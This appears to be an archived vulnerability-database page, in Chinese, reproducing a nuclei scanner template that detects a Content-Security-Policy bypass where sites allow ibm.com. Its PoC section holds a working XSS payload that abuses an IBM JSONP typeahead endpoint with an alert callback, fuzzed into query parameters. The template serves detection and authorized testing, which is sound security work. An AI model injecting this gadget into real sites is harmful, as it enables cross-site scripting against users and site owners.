---
title: 'ibm-api-csp-bypass: Content-Security-Policy Bypass - IBM API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: IBM API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ibm-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/KErvHtmOqc6yO7lN9JvLg34vcWDdzKjNZZB3G7dCQKdjuFHsZljYUVLArDylEC1m1jeXJUApYDSHdtV5XhsuXtE8RaAzz_uIcauH7bNHDoQo
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ibm-api-csp-bypass.yaml
---

# ibm-api-csp-bypass: Content-Security-Policy Bypass - IBM API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KErvHtmOqc6yO7lN9JvLg34vcWDdzKjNZZB3G7dCQKdjuFHsZljYUVLArDylEC1m1jeXJUApYDSHdtV5XhsuXtE8RaAzz_uIcauH7bNHDoQo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：IBM API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ibm-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - IBM API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,ibm-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "ibm.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: ibm_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www-api.ibm.com/search/typeahead/v1?lang=en&cc=us&query=l&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "ibm_api_csp_xss == true"
# digest: 4b0a00483046022100e5e698a83c4ab4474d6fa357e259e518eeb5e6666e535a9bf5c1741044c1671f022100ae20182f457c5932221a0edb904355915f5a042f740efe5bf4e21eca60c191b3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ibm-api-csp-bypass-content-security-policy-bypass-ibm-api.yaml`](../../pocs/2025/2025_ibm-api-csp-bypass-content-security-policy-bypass-ibm-api.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ibm-api-csp-bypass.yaml
